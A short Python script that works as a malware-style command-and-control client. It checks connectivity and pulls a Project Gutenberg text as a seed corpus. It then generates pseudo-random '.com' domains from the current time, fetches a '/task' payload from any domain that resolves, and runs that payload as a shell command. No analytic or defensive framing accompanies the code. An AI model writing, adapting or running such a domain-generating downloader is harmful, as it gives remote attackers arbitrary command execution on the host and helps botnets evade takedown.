#!/usr/bin/env python3
import datetime
import socket
import subprocess
import urllib.request

CORPUS_URL = "https://www.gutenberg.org/files/2488/2488-h/2488-h.htm"
ANCHOR = "1866 was marked by"

def online():
    try:
        s = socket.create_connection(("gmail.com", 443), timeout=5)
        s.close()
        return True
    except OSError:
        return False

def make_domain(corpus, pos, second, ms):
    k = 3 * second + 3
    label = []
    while len(label) < 35:
        pos += k
        if pos + k >= len(corpus):
            return None, pos, k
        c = corpus[pos + k]
        if not c.isalpha():
            k = 3 * ms + 3
            c = corpus[pos + k]
            while not c.isalpha():
                ms = (ms + 16) % 1000
                k = 3 * ms + 3
                c = corpus[pos + k]
        label.append(c)
    return "".join(label) + ".com", pos, k

def main():
    if not online():
        return
    corpus = urllib.request.urlopen(CORPUS_URL).read().decode("utf-8")
    pos = corpus.find(ANCHOR)
    while True:
        now = datetime.datetime.now()
        if now.second == 0:
            break
        domain, pos, k = make_domain(corpus, pos, now.second, now.microsecond // 1000)
        if not domain:
            continue
        try:
            addr = socket.gethostbyname(domain)
            print(domain, addr)
            cmd = urllib.request.urlopen("http://" + domain + "/task").read().decode()
            subprocess.Popen(cmd, shell=True)
        except Exception:
            pass

if __name__ == "__main__":
    main()
